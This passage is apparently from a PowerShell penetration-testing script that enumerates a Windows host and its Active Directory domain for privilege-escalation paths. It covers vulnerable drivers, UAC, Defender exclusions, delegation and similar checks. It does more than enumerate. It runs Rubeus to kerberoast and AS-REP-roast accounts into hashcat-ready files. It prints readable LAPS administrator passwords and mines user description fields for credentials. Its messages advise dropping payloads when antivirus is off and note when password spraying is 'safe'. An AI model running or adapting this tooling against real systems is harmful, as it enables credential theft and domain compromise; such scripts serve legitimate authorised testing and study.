        Write-Invest "Build $($script:BuildNum) may be MS16-032 vulnerable" -Cmd '[System.Environment]::OSVersion.Version.Build'
        Add-Result 'G4' 'MS16-032' 'INVESTIGATE' "build $($script:BuildNum) - verify" 'Kernel Exploit - MS16-032 Secondary Logon.md'
    }
}

# G5 - Known-vulnerable kernel drivers loaded (BYOVD).
function Test-VulnerableDrivers {
    Write-Section "G5. Vulnerable Kernel Drivers"

    $known = @{
        'capcom'  = 'Capcom.sys - arbitrary kernel exec'
        'gdrv'    = 'Gigabyte gdrv.sys - CVE-2018-19320'
        'ene'     = 'ENE driver - arbitrary kernel R/W'
        'rtcore64' = 'MSI RTCore64 - CVE-2019-16098'
        'dbutil'  = 'Dell dbutil - CVE-2021-21551'
    }
    $drivers = Get-CimInstance Win32_SystemDriver -ErrorAction SilentlyContinue | Where-Object { $_.State -eq 'Running' }
    $found = $false
    foreach ($d in $drivers) {
        foreach ($k in $known.Keys) {
            if ($d.Name -match "^$k$" -or $d.PathName -match "\\$k\.sys") {
                Write-Found "Vulnerable driver loaded: $($d.Name) - $($known[$k])" -Cmd "Get-CimInstance -ClassName Win32_SystemDriver | Where-Object { `$_.State -eq 'Running' }"
                Add-Result 'G5' 'Vulnerable Drivers' 'VULNERABLE' "$($d.Name): $($known[$k])" 'Kernel Exploit - Capcom.sys Vulnerable Driver.md'
                $found = $true
            }
        }
    }
    if (-not $found) {
        Write-Ok "No known-vulnerable kernel drivers loaded"
        Add-Result 'G5' 'Vulnerable Drivers' 'NOT_VULN' 'none loaded' ''
    }
}

# ==============================================================================
# GROUP H  -  ENVIRONMENT & CONTEXT
# ==============================================================================

# H1 - OS / patch level (informational + hotfix count).
function Test-OSPatchLevel {
    Write-Section "H1. OS / Patch Level"

    $osLine = ($script:SysInfo -split "`n" | Where-Object { $_ -match '^OS Name' } | ForEach-Object { ($_ -split ':\s*',2)[-1].Trim() })
    $verLine = ($script:SysInfo -split "`n" | Where-Object { $_ -match '^OS Version' } | ForEach-Object { ($_ -split ':\s*',2)[-1].Trim() })
    Write-Info "OS      : $osLine"
    Write-Info "Version : $verLine"
    Write-Info "Build   : $($script:BuildNum)"
    $hotfixes = Get-HotFix -ErrorAction SilentlyContinue
    Write-Info "Hotfixes: $(@($hotfixes).Count) installed"
    Add-Result 'H1' 'OS Patch Level' 'INVESTIGATE' "build $($script:BuildNum), $(@($hotfixes).Count) hotfixes - check with wesng" 'OS Patch Level.md'
}

# H2 - UAC configuration.
function Test-UACConfig {
    Write-Section "H2. UAC Configuration"

    $enableLua = Get-RegVal 'HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System' 'EnableLUA'
    $consent   = Get-RegVal 'HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System' 'ConsentPromptBehaviorAdmin'
    $tokenFilter = Get-RegVal 'HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System' 'LocalAccountTokenFilterPolicy'

    Write-Info "EnableLUA=$enableLua ConsentPromptBehaviorAdmin=$consent LocalAccountTokenFilterPolicy=$tokenFilter"
    $h2Cmd = "Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\System' -Name EnableLUA,ConsentPromptBehaviorAdmin,LocalAccountTokenFilterPolicy"
    if ($enableLua -eq 1) {
        Write-Invest "UAC enabled - if you are in Administrators, a bypass yields high integrity" -Cmd $h2Cmd
        Add-Result 'H2' 'UAC Configuration' 'INVESTIGATE' "EnableLUA=1 Consent=$consent" 'UAC Bypass.md'
    } else {
        Write-Invest "UAC disabled (EnableLUA=0)" -Cmd $h2Cmd
        Add-Result 'H2' 'UAC Configuration' 'INVESTIGATE' 'EnableLUA=0' 'UAC Bypass.md'
    }
}

# H3 - AppLocker + PowerShell language mode.
function Test-AppLockerMode {
    Write-Section "H3. AppLocker / PowerShell LanguageMode"

    Write-Info "PowerShell LanguageMode: $($ExecutionContext.SessionState.LanguageMode)"
    $applocker = Get-Item 'HKLM:\Software\Policies\Microsoft\Windows\SrpV2' -ErrorAction SilentlyContinue
    if ($applocker) {
        Write-Invest "AppLocker policy present - review for bypass opportunities" -Cmd "Get-Item 'HKLM:\Software\Policies\Microsoft\Windows\SrpV2'"
        Add-Result 'H3' 'AppLocker / LanguageMode' 'INVESTIGATE' "AppLocker configured, LM=$($ExecutionContext.SessionState.LanguageMode)" 'AppLocker Bypass.md'
    } else {
        Write-Ok "No AppLocker policy; LanguageMode=$($ExecutionContext.SessionState.LanguageMode)"
        Add-Result 'H3' 'AppLocker / LanguageMode' 'NOT_VULN' 'no AppLocker' ''
    }
}

# H4 - AV / Defender status + exclusions.
function Test-AVStatus {
    Write-Section "H4. AV / Defender Status"

    $mp = Get-MpComputerStatus -ErrorAction SilentlyContinue
    if ($mp) {
        Write-Info "RealTimeProtection=$($mp.RealTimeProtectionEnabled) AntivirusEnabled=$($mp.AntivirusEnabled)"
        if (-not $mp.RealTimeProtectionEnabled) {
            Write-Found "Real-time protection DISABLED - drop payloads without AV interference" -Cmd 'Get-MpComputerStatus'
            Add-Result 'H4' 'AV / Defender Status' 'VULNERABLE' 'RTP disabled' 'Defender-AMSI-Evasion.md'
        }
    }
    $pref = Get-MpPreference -ErrorAction SilentlyContinue
    if ($pref.ExclusionPath) {
        Write-Invest "Defender path exclusions: $($pref.ExclusionPath -join ', ')" -Cmd 'Get-MpPreference'
        Add-Result 'H4' 'Defender Exclusions' 'INVESTIGATE' "excluded paths: $($pref.ExclusionPath -join ', ')" 'Defender-AMSI-Evasion.md'
    }
    if ($pref.ExclusionProcess) {
        Write-Invest "Defender process exclusions: $($pref.ExclusionProcess -join ', ')" -Cmd 'Get-MpPreference'
        Add-Result 'H4' 'Defender Exclusions' 'INVESTIGATE' "excluded procs: $($pref.ExclusionProcess -join ', ')" 'Defender-AMSI-Evasion.md'
    }
}

# H5 - Installed applications (searchsploit fodder).
function Test-InstalledApps {
    Write-Section "H5. Installed Applications"

    $keys = @(
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*',
        'HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*'
    )
    $apps = foreach ($k in $keys) {
        Get-ItemProperty $k -ErrorAction SilentlyContinue |
            Where-Object { $_.DisplayName } |
            Select-Object DisplayName, DisplayVersion
    }
    $apps = $apps | Sort-Object DisplayName -Unique
    if ($apps) {
        foreach ($a in $apps) { Write-Info "  $($a.DisplayName)  $($a.DisplayVersion)" }
        Write-Invest "searchsploit '<app name> <version>' for each 3rd-party app above" -Cmd "Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*','HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*'"
        Add-Result 'H5' 'Installed Applications' 'INVESTIGATE' "$(@($apps).Count) apps - review versions" 'OS Patch Level.md'
    }
}

# H6 - Listening ports (internal services / pivot).
function Test-ListeningPorts {
    Write-Section "H6. Listening Ports"

    # PID -> process name map (one pass, so we don't call Get-Process per line).
    $pidName = @{}
    Get-Process -ErrorAction SilentlyContinue | ForEach-Object { $pidName[[string]$_.Id] = $_.ProcessName }

    # Parse a netstat LISTENING line into a tidy object with the owning process.
    # netstat rather than Get-NetTCPConnection: the latter is CIM-backed and commonly
    # returns nothing in restricted/low-priv contexts, which silently hid 0.0.0.0
    # listeners (e.g. SQL on 1433) on some hosts.
    $parseLine = {
        param($line)
        $p = $line -split '\s+'
        if ($p.Count -lt 5) { return $null }
        $procId = $p[-1]
        [pscustomobject]@{
            Proc  = if ($pidName[$procId]) { $pidName[$procId] } else { 'unknown' }
            Local = $p[1]
            PID   = $procId
        }
    }
    $fmt = { param($o) "{0,-18} {1,-24} PID {2}" -f $o.Proc, $o.Local, $o.PID }

    $netstat = netstat -ano 2>$null | Select-String 'LISTENING' |
               ForEach-Object { ($_.ToString()).Trim() }

    # Parsed from netstat rather than Get-NetTCPConnection: the latter is CIM-backed
    # and commonly returns nothing in restricted/low-priv contexts, which silently
    # hid 0.0.0.0 listeners (e.g. SQL on 1433) on some hosts.
    $listeners = $netstat | Where-Object { $_ -notmatch '127\.0\.0\.1|\[::1\]' } |
                 ForEach-Object { & $parseLine $_ } | Where-Object { $_ } |
                 Sort-Object Proc, { [int]($_.Local -replace '.*:') }
    if ($listeners) {
        foreach ($l in $listeners) { Write-Info ("  " + (& $fmt $l)) }
        Add-Result 'H6' 'Listening Ports' 'INVESTIGATE' "$(@($listeners).Count) non-loopback listeners" ''
    } else {
        Write-Ok "No non-loopback listeners of note"
        Add-Result 'H6' 'Listening Ports' 'NOT_VULN' 'none of note' ''
    }

    # Loopback-only listeners are a HIGH-VALUE finding: a service bound only to
    # 127.0.0.1/::1 (SQL Server, an internal web admin panel, a DAC port, etc.)
    # is invisible from the network but reachable right now from this same shell.
    # Parsed from netstat rather than Get-NetTCPConnection because the latter is
    # CIM-backed and commonly denied in restricted/low-priv contexts.
    $loopback = $netstat | Where-Object { $_ -match '127\.0\.0\.1|\[::1\]' } |
                ForEach-Object { & $parseLine $_ } | Where-Object { $_ } |
                Sort-Object Proc, { [int]($_.Local -replace '.*:') }
    if ($loopback) {
        foreach ($l in $loopback) { Write-Found ("  " + (& $fmt $l)) -Cmd "netstat -ano | Select-String LISTENING | Select-String '127\.0\.0\.1|\[::1\]'" }
        Add-Result 'H6' 'Loopback-Only Listeners' 'VULNERABLE' "$(@($loopback).Count) localhost-only service(s) - reachable directly from this shell, no tunnel needed" ''
    } else {
        Write-Ok "No loopback-only listeners of note"
        Add-Result 'H6' 'Loopback-Only Listeners' 'NOT_VULN' 'none' ''
    }
}

# H7 - Network shares.
function Test-NetworkShares {
    Write-Section "H7. Network Shares"

    $shares = Get-SmbShare -ErrorAction SilentlyContinue | Where-Object { $_.Name -notmatch '^(ADMIN|IPC|[A-Z])\$$' }
    if ($shares) {
        foreach ($s in $shares) { Write-Invest "Non-default share: $($s.Name) -> $($s.Path)" -Cmd 'Get-SmbShare' }
        Add-Result 'H7' 'Network Shares' 'INVESTIGATE' "$(@($shares).Count) non-default shares" 'Network Share Exploitation.md'
    } else {
        Write-Ok "Only default administrative shares"
        Add-Result 'H7' 'Network Shares' 'NOT_VULN' 'only default shares' ''
    }
}

# H8 - Mounted drives / extra volumes.
function Test-MountedDrives {
    Write-Section "H8. Mounted Drives / Volumes"

    $drives = Get-PSDrive -PSProvider FileSystem -ErrorAction SilentlyContinue
    foreach ($d in $drives) { Write-Info "  $($d.Name): $($d.Root)" }
    if (@($drives).Count -gt 1) {
        Add-Result 'H8' 'Mounted Drives' 'INVESTIGATE' "$(@($drives).Count) filesystem drives" 'Credential Hunting - Mounted Drives.md'
    } else {
        Add-Result 'H8' 'Mounted Drives' 'NOT_VULN' 'only system drive' ''
    }
}

# H9 - Shadow copies / VSS.
function Test-ShadowCopies {
    Write-Section "H9. Shadow Copies / VSS"

    $shadows = Get-CimInstance Win32_ShadowCopy -ErrorAction SilentlyContinue
    if ($shadows) {
        Write-Invest "$(@($shadows).Count) shadow copies present - may allow SAM/SYSTEM extraction" -Cmd 'Get-CimInstance -ClassName Win32_ShadowCopy'
        Add-Result 'H9' 'Shadow Copies' 'INVESTIGATE' "$(@($shadows).Count) shadow copies" 'Credential Hunting - Shadow Copies.md'
    } else {
        Write-Ok "No shadow copies found"
        Add-Result 'H9' 'Shadow Copies' 'NOT_VULN' 'none' ''
    }
}

# ==============================================================================
# GROUP I  -  ADVANCED / CONTEXT (checks without a dedicated vault note)
# ==============================================================================

# I1 - RPC / ALPC services running (context only; no vault note - gap in plan).
function Test-RpcServices {
    Write-Section "I1. RPC / ALPC Services"

    $rpc = Get-Service -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'RpcSs|RpcEptMapper' -and $_.Status -eq 'Running' }
    if ($rpc) {
        Write-Invest "RPC subsystem running (potential ALPC local-EoP surface - context only)" -Cmd "Get-Service | Where-Object { `$_.Name -match 'RpcSs|RpcEptMapper' -and `$_.Status -eq 'Running' }"
        Add-Result 'I1' 'RPC / ALPC Services' 'INVESTIGATE' 'RPC services running' 'ALPC RPC Exploitation.md'
    }
}

# I2 - Windows Search index DB readable (context only; no vault note - gap in plan).
function Test-WindowsSearch {
    Write-Section "I2. Windows Search Index"

    $edb = "$env:ProgramData\Microsoft\Search\Data\Applications\Windows\Windows.edb"
    if (Test-Path $edb) {
        $grant = Test-AclReadable $edb
        if ($grant) {
            Write-Invest "Windows.edb readable (may contain indexed credential fragments)" -Cmd "Get-Acl `"`$env:ProgramData\Microsoft\Search\Data\Applications\Windows\Windows.edb`""
            Add-Result 'I2' 'Windows Search Index' 'INVESTIGATE' 'Windows.edb readable' 'Windows Search Index Credentials.md'
        } else {
            Write-Ok "Windows.edb present but not readable by token"
            Add-Result 'I2' 'Windows Search Index' 'NOT_VULN' 'not readable' ''
        }
    }
}

# I3 - Group Policy in use (points to AD note; different folder).
function Test-GroupPolicy {
    Write-Section "I3. Group Policy"

    if (Get-Command Get-GPResultantSetOfPolicy -ErrorAction SilentlyContinue) {
        Write-Invest "Group Policy present - review for exploitable GPO permissions" -Cmd 'Get-Command Get-GPResultantSetOfPolicy'
        Add-Result 'I3' 'Group Policy' 'INVESTIGATE' 'GPO tooling available' '..\..\03-Active-Directory\Attacks\GPO-Abuse.md'
    } else {
        Write-Ok "Group Policy RSOP tooling not available"
        Add-Result 'I3' 'Group Policy' 'NOT_VULN' 'no GPO tooling' ''
    }
}

# ==============================================================================
# GROUP J  -  ACTIVE DIRECTORY (domain-joined only, token-based / no creds)
# ==============================================================================
#
# Everything here runs off the CURRENT logon session's Kerberos token via LDAP
# (DirectorySearcher / [adsisearcher]). It needs NO plaintext password - a shell
# running as any domain principal can bind to LDAP and enumerate. On a DC the
# SAM *is* the directory, so any authenticated context is a domain context.
#
# Each finding's "ran:" line is a COMPLETE, standalone one-liner you can paste to
# reproduce it by itself - even where the script derived the result in-memory from
# the single user pull (J2) rather than re-querying.

# RootDSE bind: the cheapest no-cred test for "are we in a domain and can we read
# it". Sets $script:DomainDN / $script:DomainName as a side effect.
function Get-DomainContext {
    try {
        $rootDse = [adsi]"LDAP://RootDSE"
        $dn = [string]$rootDse.defaultNamingContext
        if ($dn) {
            $script:DomainDN   = $dn
            $script:IsDomainJoined = $true
            if (-not $script:DomainName) {
                $script:DomainName = ($dn -replace 'DC=','' -replace ',','.')
            }
            return $true
        }
    } catch {}
    try {
        $cs = Get-WmiObject -Class Win32_ComputerSystem -ErrorAction Stop
        if ($cs.PartOfDomain) {
            $script:IsDomainJoined = $true
            $script:DomainName = $cs.Domain
            return $true
        }
    } catch {}
    $script:IsDomainJoined = $false
    return $false
}

# Run an LDAP search in the current token. Returns a result collection, or $null
# on failure (no domain / access denied). PageSize set so large domains page.
function Invoke-AdSearch {
    param([string]$Filter, [string[]]$Props = @())
    try {
        $searcher = [adsisearcher]$Filter
        $searcher.PageSize = 1000
        $searcher.SizeLimit = 0
        foreach ($p in $Props) { [void]$searcher.PropertiesToLoad.Add($p) }
        return $searcher.FindAll()
    } catch { return $null }
}

# First value of an LDAP property as a string ('' if absent).
function Get-AdProp {
    param($Result, [string]$Name)
    try {
        $v = $Result.Properties[$Name]
        if ($v -and $v.Count -gt 0) { return [string]$v[0] }
    } catch {}
    return ''
}

# All values of an LDAP property as a string array (@() if absent).
function Get-AdPropAll {
    param($Result, [string]$Name)
    try {
        $v = $Result.Properties[$Name]
        if ($v -and $v.Count -gt 0) { return @($v | ForEach-Object { [string]$_ }) }
    } catch {}
    return @()
}

function Test-ActiveDirectory {
    Write-Section "J. Active Directory (domain enumeration)"

    if (-not $script:IsDomainJoined) {
        Write-Ok "Host is not domain-joined / no LDAP bind - skipping AD enumeration" -Cmd '[adsi]"LDAP://RootDSE"'
        Add-Result 'J' 'Active Directory' 'NOT_VULN' 'not domain-joined' ''
        return
    }

    Write-Info "Domain: $($script:DomainName)   DN: $($script:DomainDN)"
    $vaultKerb   = '..\..\03-Active-Directory\Attacks\Kerberoasting.md'
    $vaultAsrep  = '..\..\03-Active-Directory\Attacks\AS-REP-Roasting.md'
    $vaultDeleg  = '..\..\03-Active-Directory\Attacks\Delegation.md'
    $vaultAcl    = '..\..\03-Active-Directory\Attacks\ACL-Abuse.md'
    $cap = 50

    # ---- J1. Domain info: SID, DCs, functional level, MAQ, password policy ----
    Write-Section "J1. Domain Info / Policy"
    try {
        $domObj = [adsi]"LDAP://$($script:DomainDN)"
        $maq = [string]$domObj.Properties['ms-DS-MachineAccountQuota'][0]
        if ($maq -ne '') {
            if ([int]$maq -gt 0) {
                Write-Invest "MachineAccountQuota = $maq (non-zero -> any domain user can add computer accounts: RBCD / noPac primitive)" `
                    -Cmd '([adsi]"LDAP://$(([adsi]''LDAP://RootDSE'').defaultNamingContext)").Properties[''ms-DS-MachineAccountQuota'']'
                Add-Result 'J1' 'Machine Account Quota' 'INVESTIGATE' "MAQ=$maq (RBCD/noPac candidate)" $vaultDeleg
            } else {
                Write-Ok "MachineAccountQuota = 0 (users cannot add computer accounts)"
                Add-Result 'J1' 'Machine Account Quota' 'NOT_VULN' 'MAQ=0' ''
            }
        }
    } catch {}
    $dcs = Invoke-AdSearch '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))' @('dNSHostName')
    if ($dcs) {
        foreach ($dc in $dcs) { Write-Info "  DC: $(Get-AdProp $dc 'dNSHostName')" }
    }
    $pw = (net.exe accounts 2>$null | Out-String)
    if ($pw) {
        $lockout = ($pw -split "`n" | Where-Object { $_ -match 'lockout threshold' }) -join ''
        $minlen  = ($pw -split "`n" | Where-Object { $_ -match 'Minimum password length' }) -join ''
        if ($lockout) { Write-Info "  $($lockout.Trim())" }
        if ($minlen)  { Write-Info "  $($minlen.Trim())" }
        if ($lockout -match 'Never') {
            Write-Invest "Lockout threshold is Never -> password spraying is safe (no lockout risk)" -Cmd 'net accounts'
            Add-Result 'J1' 'Password Policy' 'INVESTIGATE' 'no account lockout - spray-safe' ''
        }
    }

    # ---- J2. Users (single pull) + description/info credential mining ----------
    Write-Section "J2. Domain Users"
    $script:DomainUsers = @()
    $userRes = Invoke-AdSearch '(&(objectCategory=person)(objectClass=user))' `
        @('sAMAccountName','description','info','userAccountControl','servicePrincipalName','adminCount','memberOf')
    if ($userRes) {
        foreach ($u in $userRes) {
            $uacStr = Get-AdProp $u 'userAccountControl'
            $script:DomainUsers += [pscustomobject]@{
                Sam        = Get-AdProp $u 'sAMAccountName'
                Desc       = Get-AdProp $u 'description'
                Info       = Get-AdProp $u 'info'
                Uac        = if ($uacStr -ne '') { [int]$uacStr } else { 0 }
                Spns       = Get-AdPropAll $u 'servicePrincipalName'
                AdminCount = Get-AdProp $u 'adminCount'
            }
        }
        Write-Info "  $($script:DomainUsers.Count) domain user(s) enumerated"
        $shown = 0
        foreach ($u in $script:DomainUsers) {
            if ($shown -ge $cap) { Write-Info "  ... (+$($script:DomainUsers.Count - $cap) more, see transcript)"; break }
            Write-Info "    $($u.Sam)"
            $shown++
        }
        Write-Info "  (full list reproducible with the command below)"
        Write-Host "      ran: ([adsisearcher]'(&(objectCategory=person)(objectClass=user))').FindAll().Properties.samaccountname" -ForegroundColor DarkGray
        Add-Result 'J2' 'Domain Users' 'INVESTIGATE' "$($script:DomainUsers.Count) users enumerated" ''

        # Credential mining: passwords stashed in description / info fields.
        $credRx = 'pass|pwd|pw\s*[:=]|cred|secret|logon|account'
        $hits = $script:DomainUsers | Where-Object { ($_.Desc -match $credRx) -or ($_.Info -match $credRx) }
        if ($hits) {
            foreach ($h in $hits) {
                $txt = @($h.Desc, $h.Info | Where-Object { $_ }) -join ' | '
                Write-Found "Credential-like text on $($h.Sam): $txt" `
                    -Cmd '([adsisearcher]''(&(objectCategory=person)(objectClass=user)(description=*))'').FindAll() | %{ "$($_.Properties.samaccountname): $($_.Properties.description)" }'
                Add-Result 'J2' 'Domain Cred in Description' 'VULNERABLE' "$($h.Sam): $txt" ''
            }
        } else {
            Write-Ok "No credential-like strings in user description/info fields"
        }
    } else {
        Write-Ok "Could not enumerate domain users (LDAP bind failed under this token)"
        Add-Result 'J2' 'Domain Users' 'NOT_VULN' 'LDAP enumeration failed' ''
    }

    # ---- J3. Groups + privileged membership + adminCount=1 ---------------------
    Write-Section "J3. Privileged Groups"
    $privGroups = 'Domain Admins','Enterprise Admins','Administrators','Schema Admins',
                  'Account Operators','Backup Operators','Server Operators','Print Operators',
                  'DnsAdmins','Group Policy Creator Owners'
    foreach ($g in $privGroups) {
        $gRes = Invoke-AdSearch "(&(objectCategory=group)(cn=$g))" @('member')
        if ($gRes) {
            foreach ($grp in $gRes) {
                $members = Get-AdPropAll $grp 'member'
                if ($members.Count -gt 0) {
                    $names = $members | ForEach-Object { ($_ -split ',')[0] -replace '^CN=','' }
                    Write-Invest "$g ($($members.Count)): $([string]::Join(', ', $names))" `
                        -Cmd "([adsisearcher]'(&(objectCategory=group)(cn=$g))').FindAll().Properties.member"
                    Add-Result 'J3' 'Privileged Group' 'INVESTIGATE' "${g}: $([string]::Join(', ', $names))" ''
                }
            }
        }
    }

    # ---- J4. Computers + OS versions ------------------------------------------
    Write-Section "J4. Domain Computers"
    $compRes = Invoke-AdSearch '(&(objectCategory=computer))' @('dNSHostName','operatingSystem')
    if ($compRes) {
        $compCount = @($compRes).Count
        Write-Info "  $compCount computer object(s)"
        $shown = 0
        foreach ($c in $compRes) {
            if ($shown -ge $cap) { Write-Info "  ... (+$($compCount - $cap) more, see transcript)"; break }
            $os = Get-AdProp $c 'operatingSystem'
            Write-Info "    $(Get-AdProp $c 'dNSHostName')  [$os]"
            $shown++
        }
        Write-Host "      ran: ([adsisearcher]'(objectCategory=computer)').FindAll() | %{ `$_.Properties.dnshostname, `$_.Properties.operatingsystem }" -ForegroundColor DarkGray
        Add-Result 'J4' 'Domain Computers' 'INVESTIGATE' "$compCount computers" ''
    }

    # ---- J5. Kerberoastable (derived from J2 user pull) ------------------------
    Write-Section "J5. Kerberoastable Accounts"
    $kerb = $script:DomainUsers | Where-Object { $_.Spns.Count -gt 0 -and $_.Sam -ne 'krbtgt' }
    if ($kerb) {
        foreach ($k in $kerb) {
            Write-Found "Kerberoastable: $($k.Sam)  SPN(s): $([string]::Join('; ', $k.Spns))" `
                -Cmd '([adsisearcher]''(&(samAccountType=805306368)(servicePrincipalName=*)(!(sAMAccountName=krbtgt)))'').FindAll().Properties.samaccountname'
        }
        if (Test-HasRubeus) {
            $kerbOut = Join-Path (Get-Location).Path 'kerb.hash'
            Write-Invest "Rubeus.exe present -> requesting TGS hashes (writing $kerbOut)" -Cmd ".\Rubeus.exe kerberoast /nowrap /outfile:`"$kerbOut`""
            & $script:RubeusExe kerberoast /nowrap /outfile:"$kerbOut" 2>&1 | ForEach-Object { Write-Info "  rubeus: $_" }
            if (Test-Path $kerbOut) {
                Write-Found "TGS hashes written: $kerbOut" -Cmd "Get-Content '$kerbOut'"
                Add-Result 'J5' 'Kerberoastable' 'VULNERABLE' "$(@($kerb).Count) SPN account(s) - hashes at $kerbOut -> hashcat -m 13100" $vaultKerb
            } else {
                Write-CmdErr "Rubeus ran but produced no output file (AV may have blocked it, or no roastable TGS returned)"
                Add-Result 'J5' 'Kerberoastable' 'INVESTIGATE' "$(@($kerb).Count) SPN account(s) - Rubeus produced no hash file, run manually" $vaultKerb
            }
        } else {
            Write-Invest "No Rubeus.exe - roast from Kali (GetUserSPNs) or drop Rubeus.exe next to this script" `
                -Cmd 'impacket-GetUserSPNs <domain>/<user> -dc-ip <DC> -request   # (from Kali, needs creds)'
            Add-Result 'J5' 'Kerberoastable' 'INVESTIGATE' "$(@($kerb).Count) SPN account(s) - request TGS then hashcat -m 13100" $vaultKerb
        }
    } else {
        Write-Ok "No Kerberoastable accounts (no non-krbtgt users with SPNs)"
        Add-Result 'J5' 'Kerberoastable' 'NOT_VULN' 'no SPN accounts' ''
    }

    # ---- J6. AS-REP roastable (derived from J2 user pull) ----------------------
    Write-Section "J6. AS-REP Roastable Accounts"
    $asrep = $script:DomainUsers | Where-Object { ($_.Uac -band 0x400000) -ne 0 }
    if ($asrep) {
        foreach ($a in $asrep) {
            Write-Found "AS-REP roastable (no Kerberos pre-auth): $($a.Sam)" `
                -Cmd '([adsisearcher]''(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))'').FindAll().Properties.samaccountname'
        }
        if (Test-HasRubeus) {
            $asrepOut = Join-Path (Get-Location).Path 'asrep.hash'
            Write-Invest "Rubeus.exe present -> requesting AS-REP hashes (writing $asrepOut)" -Cmd ".\Rubeus.exe asreproast /nowrap /outfile:`"$asrepOut`""
            & $script:RubeusExe asreproast /nowrap /outfile:"$asrepOut" 2>&1 | ForEach-Object { Write-Info "  rubeus: $_" }
            if (Test-Path $asrepOut) {
                Write-Found "AS-REP hashes written: $asrepOut" -Cmd "Get-Content '$asrepOut'"
                Add-Result 'J6' 'AS-REP Roastable' 'VULNERABLE' "$(@($asrep).Count) account(s) - hashes at $asrepOut -> hashcat -m 18200" $vaultAsrep
            } else {
                Write-CmdErr "Rubeus ran but produced no output file (AV may have blocked it, or nothing returned)"
                Add-Result 'J6' 'AS-REP Roastable' 'INVESTIGATE' "$(@($asrep).Count) account(s) - Rubeus produced no hash file, run manually" $vaultAsrep
            }
        } else {
            Write-Invest "No Rubeus.exe - roast from Kali (GetNPUsers) or drop Rubeus.exe next to this script" `
                -Cmd 'impacket-GetNPUsers <domain>/ -dc-ip <DC> -usersfile users.txt -no-pass   # (from Kali)'
            Add-Result 'J6' 'AS-REP Roastable' 'INVESTIGATE' "$(@($asrep).Count) account(s) - request AS-REP then hashcat -m 18200" $vaultAsrep
        }
    } else {
        Write-Ok "No AS-REP roastable accounts (all require Kerberos pre-auth)"
        Add-Result 'J6' 'AS-REP Roastable' 'NOT_VULN' 'all require pre-auth' ''
    }

    # ---- J7. Delegation: unconstrained / constrained / RBCD --------------------
    Write-Section "J7. Delegation"
    $delegFound = $false
    # Unconstrained (TRUSTED_FOR_DELEGATION 0x80000) - DCs have this by design.
    $uncon = Invoke-AdSearch '(userAccountControl:1.2.840.113556.1.4.803:=524288)' @('sAMAccountName','userAccountControl')
    if ($uncon) {
        foreach ($o in $uncon) {
            $sam = Get-AdProp $o 'sAMAccountName'
            $uac = [int](Get-AdProp $o 'userAccountControl')
            if (($uac -band 0x2000) -ne 0) {
                Write-Info "  Unconstrained: $sam [DC - expected]"
            } else {
                $delegFound = $true
                Write-Found "Unconstrained delegation on non-DC: $sam -> capture any auth as that host's TGT" `
                    -Cmd '([adsisearcher]''(userAccountControl:1.2.840.113556.1.4.803:=524288)'').FindAll().Properties.samaccountname'
                Add-Result 'J7' 'Unconstrained Delegation' 'INVESTIGATE' "$sam (non-DC)" $vaultDeleg
            }
        }
    }
    # Constrained (msDS-AllowedToDelegateTo)
    $con = Invoke-AdSearch '(msDS-AllowedToDelegateTo=*)' @('sAMAccountName','msDS-AllowedToDelegateTo')
    if ($con) {
        foreach ($o in $con) {
            $delegFound = $true
            $sam = Get-AdProp $o 'sAMAccountName'
            $to  = [string]::Join('; ', (Get-AdPropAll $o 'msDS-AllowedToDelegateTo'))
            Write-Found "Constrained delegation: $sam -> $to" `
                -Cmd '([adsisearcher]''(msDS-AllowedToDelegateTo=*)'').FindAll() | %{ "$($_.Properties.samaccountname) -> $($_.Properties[''msds-allowedtodelegateto''])" }'
            Add-Result 'J7' 'Constrained Delegation' 'INVESTIGATE' "$sam -> $to" $vaultDeleg
        }
    }
    # RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity)
    $rbcd = Invoke-AdSearch '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' @('sAMAccountName')
    if ($rbcd) {
        foreach ($o in $rbcd) {
            $delegFound = $true
            $sam = Get-AdProp $o 'sAMAccountName'
            Write-Found "Resource-based constrained delegation configured on: $sam" `
                -Cmd '([adsisearcher]''(msDS-AllowedToActOnBehalfOfOtherIdentity=*)'').FindAll().Properties.samaccountname'
            Add-Result 'J7' 'RBCD' 'INVESTIGATE' "$sam" $vaultDeleg
        }
    }
    if (-not $delegFound) {
        Write-Ok "No abusable delegation (only DCs hold delegation rights)"
        Add-Result 'J7' 'Delegation' 'NOT_VULN' 'none abusable' ''
    }

    # ---- J8. LAPS readable -----------------------------------------------------
    Write-Section "J8. LAPS"
    $laps = Invoke-AdSearch '(ms-Mcs-AdmPwd=*)' @('sAMAccountName','ms-Mcs-AdmPwd')
    if ($laps) {
        foreach ($o in $laps) {
            $sam = Get-AdProp $o 'sAMAccountName'
            $pwv = Get-AdProp $o 'ms-Mcs-AdmPwd'
            Write-Found "LAPS password READABLE for $sam : $pwv" `
                -Cmd '([adsisearcher]''(ms-Mcs-AdmPwd=*)'').FindAll() | %{ "$($_.Properties.samaccountname): $($_.Properties[''ms-mcs-admpwd''])" }'
            Add-Result 'J8' 'LAPS Readable' 'VULNERABLE' "$sam local admin password readable" ''
        }
    } else {
        Write-Ok "No readable LAPS passwords (not deployed, or no read rights)"
        Add-Result 'J8' 'LAPS' 'NOT_VULN' 'none readable' ''
    }

    # ---- J9. gMSA readable managed passwords -----------------------------------
    Write-Section "J9. gMSA"
    $gmsa = Invoke-AdSearch '(objectClass=msDS-GroupManagedServiceAccount)' @('sAMAccountName','msDS-ManagedPassword')
    if ($gmsa) {
        foreach ($o in $gmsa) {
            $sam = Get-AdProp $o 'sAMAccountName'
            $readable = ($o.Properties['msDS-ManagedPassword'] -and $o.Properties['msDS-ManagedPassword'].Count -gt 0)
            if ($readable) {
                Write-Found "gMSA $sam managed password is READABLE by this token" `
                    -Cmd '([adsisearcher]''(objectClass=msDS-GroupManagedServiceAccount)'').FindAll().Properties[''msds-managedpassword'']'
